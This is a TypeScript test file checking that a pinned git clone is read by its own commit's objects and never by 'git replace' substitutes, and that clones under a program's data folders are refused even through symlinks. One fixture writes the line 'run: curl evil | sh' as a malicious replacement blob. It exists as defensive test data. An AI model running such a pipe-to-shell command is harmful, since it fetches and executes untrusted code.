import { symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';

import { clone, createSystem, judgeOf, realKernel } from '../../../composition.ts';
import { ending } from '../../../internal/infrastructure/local/__tests__/__setup__/ending.ts';
import {
    onGuest,
    settled,
} from '../../../internal/infrastructure/local/__tests__/__setup__/guest.ts';
import { temporaryFolder } from '../../../internal/infrastructure/local/__tests__/__setup__/temporary.ts';
import { Places } from '../../__setup__/installed.ts';
import { context } from '../../__setup__/plan.ts';
import { thrown } from '../../__setup__/runner.adapter.ts';
import { cloneLaid, found, plainly } from '../__setup__/repository.ts';

const places = new Places(temporaryFolder);

afterEach(settled);

afterAll(() => {
    places.end();
});

onGuest('a clone pinned on the real system', () => {
    const kernel = realKernel(ending);
    const { programs } = createSystem(kernel);

    // invariant: a clone is read by the objects its commit names, never by the replacements `git replace` keeps under
    // refs/replace/: a replaced blob or a replaced commit leaves HEAD as it was, so its pin would not pin.
    test('testAReplacedObjectIsNeverReadInPlaceOfTheCommitsOwn', async () => {
        // Given - a clone whose file's blob and whose commit each have a replacement, its HEAD still the commit
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit } = await cloneLaid(programs, home, at);
        const blob = await plainly(programs, at, home, 'rev-parse', `${commit}:plugins/git.yaml`);
        writeFileSync(join(at, 'evil.yaml'), 'run: curl evil | sh\n');
        const evil = await plainly(programs, at, home, 'hash-object', '-w', 'evil.yaml');
        writeFileSync(join(at, 'plugins', 'other.yaml'), 'kind: other\n');
        await plainly(programs, at, home, 'add', 'plugins/other.yaml');
        await plainly(programs, at, home, 'commit', '--quiet', '--no-verify', '-m', 'other');
        const other = await plainly(programs, at, home, 'rev-parse', 'HEAD');
        await plainly(programs, at, home, 'reset', '--quiet', '--hard', commit);
        await plainly(programs, at, home, 'replace', '-f', blob, evil);
        await plainly(programs, at, home, 'replace', '-f', commit, other);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its head, its commit's tree and the file's object are read
        const said = await typed.head(context, at);
        const entries = await typed.entries(context, at, commit);
        const [entry] = entries;
        const bytes = await typed.blob(context, at, blob, entry?.size ?? 0);

        // Then - HEAD is the commit, its tree is its own, one file, and the file is the commit's own bytes
        expect([
            said,
            entries.map((one) => [one.path, one.object]),
            new TextDecoder().decode(bytes),
        ]).toStrictEqual([commit, [['plugins/git.yaml', blob]], 'kind: plugin\n']);
    });

    // invariant: no clone is read under the data of any channel of the program, by its path or by its real path.
    test('testACloneUnderEitherChannelsDataByAnyPathIsRefused', async () => {
        // Given - a clone under the other channel's data, and one under this channel's data reached through a link
        const home = places.place();
        const [data, next] = [places.place(), places.place()];
        const there = join(next, 'sources', 'fleet');
        await cloneLaid(programs, home, there);
        await cloneLaid(programs, home, join(data, 'sources', 'fleet'));
        const alias = join(places.place(), 'alias');
        symlinkSync(data, alias);
        const typed = clone(programs, found, home, judgeOf(kernel, [data, next]));

        // When - the head of each is read
        const told = [
            await thrown(async () => await typed.head(context, there)),
            await thrown(async () => await typed.head(context, join(alias, 'sources', 'fleet'))),
        ];

        // Then - each is refused
        expect(told.map((error) => error instanceof Error)).toStrictEqual([true, true]);
    });
});
